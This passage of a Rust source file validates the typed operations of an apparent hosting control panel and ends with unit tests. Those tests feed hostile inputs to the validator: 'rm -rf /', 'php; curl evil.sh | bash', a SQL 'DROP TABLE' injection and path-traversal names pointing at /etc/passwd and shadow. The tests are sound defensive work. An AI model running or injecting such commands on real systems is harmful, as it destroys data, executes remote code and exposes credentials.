            Self::WebsiteRenewSsl { domain } => validate_domain_name(domain),
            Self::WebsiteHealthCheck { domain, site_slug } => {
                validate_domain_name(domain)?;
                validate_site_slug(site_slug)
            }
            Self::BackupCreate {
                site_slug,
                retention_days,
            } => {
                validate_site_slug(site_slug)?;
                if *retention_days == 0 || *retention_days > 365 {
                    return Err(RegistryError::InvalidParameters(
                        "retention_days must be 1..=365".into(),
                    ));
                }
                Ok(())
            }
            Self::BackupRestore {
                site_slug,
                archive_name,
            } => {
                validate_site_slug(site_slug)?;
                validate_slug(archive_name, "archive_name")
            }
            Self::CronUpsert {
                job_slug,
                schedule,
                site_slug,
                command_kind,
            } => {
                validate_site_slug(job_slug)?;
                validate_site_slug(site_slug)?;
                validate_cron_schedule(schedule)?;
                if !matches!(
                    command_kind.as_str(),
                    "wp_cron" | "artisan_schedule" | "backup_site"
                ) {
                    return Err(RegistryError::InvalidParameters(
                        "command_kind must be one of: wp_cron, artisan_schedule, backup_site"
                            .into(),
                    ));
                }
                Ok(())
            }
            Self::CronRemove { job_slug } => validate_site_slug(job_slug),
            Self::GitDeploy {
                site_slug,
                repo_url,
                branch,
                ..
            } => {
                validate_site_slug(site_slug)?;
                if !repo_url.starts_with("https://")
                    || repo_url
                        .chars()
                        .any(|c| c.is_whitespace() || matches!(c, ';' | '&' | '|'))
                {
                    return Err(RegistryError::InvalidParameters(
                        "repo_url must be a clean HTTPS URL".into(),
                    ));
                }
                validate_slug(branch, "branch")
            }
            Self::FirewallAllowPort { port, protocol }
            | Self::FirewallDenyPort { port, protocol } => {
                if *port == 0 {
                    return Err(RegistryError::InvalidParameters(
                        "port must be 1..=65535".into(),
                    ));
                }
                if !matches!(protocol.as_str(), "tcp" | "udp") {
                    return Err(RegistryError::InvalidParameters(
                        "protocol must be 'tcp' or 'udp'".into(),
                    ));
                }
                Ok(())
            }
            Self::StorageInspect | Self::DockerStatus => Ok(()),
            Self::SiteSetQuota { site_slug, disk_mb } => {
                validate_site_slug(site_slug)?;
                if *disk_mb == 0 {
                    return Err(RegistryError::InvalidParameters(
                        "disk_mb must be > 0".into(),
                    ));
                }
                Ok(())
            }
            Self::SiteToggleWaf { domain, .. } => validate_domain_name(domain),
            Self::BackupOffsiteSync {
                site_slug,
                remote_name,
            } => {
                validate_site_slug(site_slug)?;
                validate_slug(remote_name, "remote_name")
            }
            Self::SftpConfigureUser { site_slug, .. } => validate_site_slug(site_slug),
            Self::ApplicationConfigWrite { content, .. } => {
                if content.len() > 256 * 1024 || content.contains('\0') {
                    return Err(RegistryError::InvalidParameters(
                        "config content exceeds 256 KiB or contains NUL bytes".into(),
                    ));
                }
                Ok(())
            }
            Self::ApplicationConfigRestore {
                app_id,
                backup_name,
            } => {
                let prefix = format!("{}-", app_id.as_str());
                if backup_name.contains("..")
                    || backup_name.contains('/')
                    || backup_name.contains('\\')
                    || !backup_name.starts_with(&prefix)
                    || !backup_name.ends_with(".conf")
                {
                    return Err(RegistryError::InvalidParameters(
                        "invalid backup_name for application restore".into(),
                    ));
                }
                Ok(())
            }
            Self::ApplicationConfigValidate { .. } | Self::RedisManageService { .. } => Ok(()),
            Self::RedisSetPersistence {
                rdb_save_rules,
                aof_fsync,
                ..
            } => {
                if !matches!(aof_fsync.as_str(), "always" | "everysec" | "no") {
                    return Err(RegistryError::InvalidParameters(
                        "aof_fsync must be 'always', 'everysec', or 'no'".into(),
                    ));
                }
                for rule in rdb_save_rules {
                    let parts: Vec<&str> = rule.split_whitespace().collect();
                    if parts.len() != 2
                        || parts[0].parse::<u64>().is_err()
                        || parts[1].parse::<u64>().is_err()
                    {
                        return Err(RegistryError::InvalidParameters(format!(
                            "invalid RDB save rule '{rule}'; expected '<seconds> <changes>'"
                        )));
                    }
                }
                Ok(())
            }
            Self::DatabaseGrantPrivileges {
                database_name,
                username,
                privileges,
                ..
            }
            | Self::DatabaseRevokePrivileges {
                database_name,
                username,
                privileges,
                ..
            } => {
                validate_db_identifier(database_name, "database_name")?;
                validate_db_identifier(username, "username")?;
                if privileges.is_empty() {
                    return Err(RegistryError::InvalidParameters(
                        "privileges must not be empty".into(),
                    ));
                }
                for p in privileges {
                    if !matches!(
                        p.as_str(),
                        "SELECT"
                            | "INSERT"
                            | "UPDATE"
                            | "DELETE"
                            | "CREATE"
                            | "DROP"
                            | "ALTER"
                            | "INDEX"
                            | "ALL PRIVILEGES"
                    ) {
                        return Err(RegistryError::InvalidParameters(format!(
                            "disallowed privilege '{p}'"
                        )));
                    }
                }
                Ok(())
            }
            Self::DatabaseUserSetPassword {
                username, password, ..
            } => {
                validate_db_identifier(username, "username")?;
                if password.len() < 8 {
                    return Err(RegistryError::InvalidParameters(
                        "database password must be at least 8 characters".into(),
                    ));
                }
                Ok(())
            }
        }
    }
}

fn req_str(params: &serde_json::Value, key: &str) -> Result<String, RegistryError> {
    params
        .get(key)
        .and_then(|v| v.as_str())
        .map(str::to_string)
        .ok_or_else(|| RegistryError::InvalidParameters(format!("missing string field '{key}'")))
}

fn req_engine(params: &serde_json::Value) -> Result<WebServerEngine, RegistryError> {
    serde_json::from_value(
        params
            .get("engine")
            .cloned()
            .ok_or_else(|| RegistryError::InvalidParameters("missing field 'engine'".into()))?,
    )
    .map_err(|e| RegistryError::InvalidParameters(e.to_string()))
}

fn req_db_engine(params: &serde_json::Value) -> Result<DatabaseEngine, RegistryError> {
    serde_json::from_value(
        params
            .get("engine")
            .cloned()
            .ok_or_else(|| RegistryError::InvalidParameters("missing field 'engine'".into()))?,
    )
    .map_err(|e| RegistryError::InvalidParameters(e.to_string()))
}

/// Validates a safe lowercase identifier (`[a-z0-9][a-z0-9._-]{0,63}`).
pub fn validate_slug(value: &str, field: &str) -> Result<(), RegistryError> {
    if value.is_empty() || value.len() > 64 {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' must be 1..=64 characters"
        )));
    }
    let mut chars = value.chars();
    let first = chars.next().unwrap_or_default();
    if !first.is_ascii_lowercase() && !first.is_ascii_digit() {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' must start with a lowercase letter or digit"
        )));
    }
    if !chars.all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || matches!(c, '.' | '-' | '_'))
    {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' contains disallowed characters"
        )));
    }
    Ok(())
}

/// Validates supported PHP major.minor version format (e.g. `7.4`, `8.0`, `8.1`, `8.2`, `8.3`, `8.4`).
pub fn validate_php_version(version: &str) -> Result<(), RegistryError> {
    let valid = matches!(version, "7.4" | "8.0" | "8.1" | "8.2" | "8.3" | "8.4");
    if !valid {
        return Err(RegistryError::InvalidParameters(format!(
            "unsupported PHP version '{version}' (allowed: 7.4, 8.0, 8.1, 8.2, 8.3, 8.4)"
        )));
    }
    Ok(())
}

/// Validates MySQL/MariaDB database or user identifiers (`[a-zA-Z0-9_]{1,32}`).
pub fn validate_db_identifier(value: &str, field: &str) -> Result<(), RegistryError> {
    if value.is_empty() || value.len() > 32 {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' must be 1..=32 characters"
        )));
    }
    if !value.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' may only contain ASCII alphanumeric characters and '_'"
        )));
    }
    if field == "database_name"
        && matches!(
            value.to_ascii_lowercase().as_str(),
            "mysql" | "information_schema" | "performance_schema" | "sys"
        )
    {
        return Err(RegistryError::InvalidParameters(format!(
            "cannot target protected system schema '{value}'"
        )));
    }
    Ok(())
}

/// Validates MySQL/MariaDB host specifiers (`localhost`, `127.0.0.1`, `%`, or IPv4).
pub fn validate_db_host(host: &str) -> Result<(), RegistryError> {
    if host == "localhost" || host == "127.0.0.1" || host == "%" {
        return Ok(());
    }
    if host.parse::<std::net::Ipv4Addr>().is_ok() {
        return Ok(());
    }
    Err(RegistryError::InvalidParameters(format!(
        "disallowed database host '{host}'"
    )))
}

/// Validates a DNS domain name (`example.com`, `sub.example.co.id`) without wildcards or shell chars.
pub fn validate_domain_name(domain: &str) -> Result<(), RegistryError> {
    if domain.is_empty() || domain.len() > 253 || !domain.contains('.') {
        return Err(RegistryError::InvalidParameters(format!(
            "invalid domain name '{domain}'"
        )));
    }
    for label in domain.split('.') {
        if label.is_empty() || label.len() > 63 || label.starts_with('-') || label.ends_with('-') {
            return Err(RegistryError::InvalidParameters(format!(
                "invalid domain label in '{domain}'"
            )));
        }
        if !label
            .chars()
            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-')
        {
            return Err(RegistryError::InvalidParameters(format!(
                "domain '{domain}' must be lowercase ASCII alphanumeric or hyphen"
            )));
        }
    }
    Ok(())
}

/// Validates a site slug suitable for Linux usernames (`ru_<slug>`) and directories (`[a-z0-9_]{2,24}`).
pub fn validate_site_slug(slug: &str) -> Result<(), RegistryError> {
    if slug.len() < 2 || slug.len() > 24 {
        return Err(RegistryError::InvalidParameters(
            "site_slug must be 2..=24 characters".into(),
        ));
    }
    let first = slug.chars().next().unwrap_or_default();
    if !first.is_ascii_lowercase() {
        return Err(RegistryError::InvalidParameters(
            "site_slug must start with a lowercase letter".into(),
        ));
    }
    if !slug
        .chars()
        .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '_')
    {
        return Err(RegistryError::InvalidParameters(
            "site_slug may only contain lowercase letters, digits, and '_'".into(),
        ));
    }
    Ok(())
}

/// Validates an email address for Let's Encrypt registration.
pub fn validate_email(email: &str) -> Result<(), RegistryError> {
    let Some((local, host)) = email.split_once('@') else {
        return Err(RegistryError::InvalidParameters(
            "invalid email address".into(),
        ));
    };
    if local.is_empty()
        || local.len() > 64
        || local
            .chars()
            .any(|c| c.is_whitespace() || matches!(c, ';' | '&' | '|' | '\'' | '"'))
    {
        return Err(RegistryError::InvalidParameters(
            "invalid email local part".into(),
        ));
    }
    validate_domain_name(host)
}

/// Validates a 5-field cron schedule (`m h dom mon dow`) without shell metacharacters.
pub fn validate_cron_schedule(schedule: &str) -> Result<(), RegistryError> {
    let fields: Vec<&str> = schedule.split_whitespace().collect();
    if fields.len() != 5 {
        return Err(RegistryError::InvalidParameters(
            "cron schedule must have exactly 5 whitespace-separated fields".into(),
        ));
    }
    for f in fields {
        if !f
            .chars()
            .all(|c| c.is_ascii_digit() || matches!(c, '*' | '/' | ',' | '-'))
        {
            return Err(RegistryError::InvalidParameters(format!(
                "invalid cron field '{f}'"
            )));
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::{RegistryError, TypedOperation};
    use serde_json::json;

    #[test]
    fn rejects_arbitrary_shell_and_injection_parameters() {
        assert!(matches!(
            TypedOperation::parse_and_validate("shell.exec", &json!({"cmd": "rm -rf /"})),
            Err(RegistryError::UnknownOperation(_))
        ));

        assert!(matches!(
            TypedOperation::parse_and_validate(
                "package.install",
                &json!({"manifest_id": "php; curl evil.sh | bash"})
            ),
            Err(RegistryError::InvalidParameters(_))
        ));

        assert!(matches!(
            TypedOperation::parse_and_validate(
                "database.create",
                &json!({"engine": "mysql", "database_name": "app; DROP TABLE mysql.user;"})
            ),
            Err(RegistryError::InvalidParameters(_))
        ));
    }

    #[test]
    fn parses_valid_php_and_nginx_operations() {
        let op = TypedOperation::parse_and_validate(
            "php.install_extension",
            &json!({"version": "8.3", "extension": "mbstring"}),
        )
        .expect("valid php ext");
        assert_eq!(op.operation_name(), "php.install_extension");

        let nginx = TypedOperation::parse_and_validate(
            "webserver.test_config",
            &json!({"engine": "nginx"}),
        )
        .expect("valid nginx test");
        assert_eq!(nginx.operation_name(), "webserver.test_config");
    }

    #[test]
    fn validates_application_config_operations_and_rejects_traversal() {
        let valid_write = TypedOperation::parse_and_validate(
            "application.config_write",
            &json!({"app_id": "nginx", "content": "events { worker_connections 1024; }"}),
        )
        .expect("valid write");
        assert_eq!(valid_write.operation_name(), "application.config_write");

        assert!(TypedOperation::parse_and_validate(
            "application.config_write",
            &json!({"app_id": "../../etc/passwd", "content": "bad"}),
        )
        .is_err());

        assert!(TypedOperation::parse_and_validate(
            "application.config_restore",
            &json!({"app_id": "nginx", "backup_name": "../shadow.conf"}),
        )
        .is_err());

        let redis_svc = TypedOperation::parse_and_validate(
            "redis.manage_service",
            &json!({"action": "restart"}),
        )
        .expect("valid redis service");
        assert_eq!(redis_svc.operation_name(), "redis.manage_service");

        assert!(TypedOperation::parse_and_validate(
            "redis.set_persistence",
            &json!({"rdb_enabled": true, "rdb_save_rules": ["900 1"], "aof_enabled": true, "aof_fsync": "everysec"}),
        )
        .is_ok());
        assert!(TypedOperation::parse_and_validate(
            "redis.set_persistence",
            &json!({"aof_fsync": "invalid; rm -rf /"}),
        )
        .is_err());

        assert!(TypedOperation::parse_and_validate(
            "database.grant_privileges",
            &json!({"engine": "mariadb", "database_name": "app_db", "username": "app_user", "privileges": ["SELECT", "INSERT"]}),
        )
        .is_ok());
        assert!(TypedOperation::parse_and_validate(
            "database.grant_privileges",
            &json!({"engine": "mysql", "database_name": "app_db", "username": "app_user", "privileges": ["SUPER"]}),
        )
        .is_err());
        assert!(TypedOperation::parse_and_validate(
            "database.drop",
            &json!({"engine": "mysql", "database_name": "mysql"}),
        )
        .is_err());
        assert!(TypedOperation::parse_and_validate(
            "database.drop",
            &json!({"engine": "mariadb", "database_name": "information_schema"}),
        )
        .is_err());
    }
}
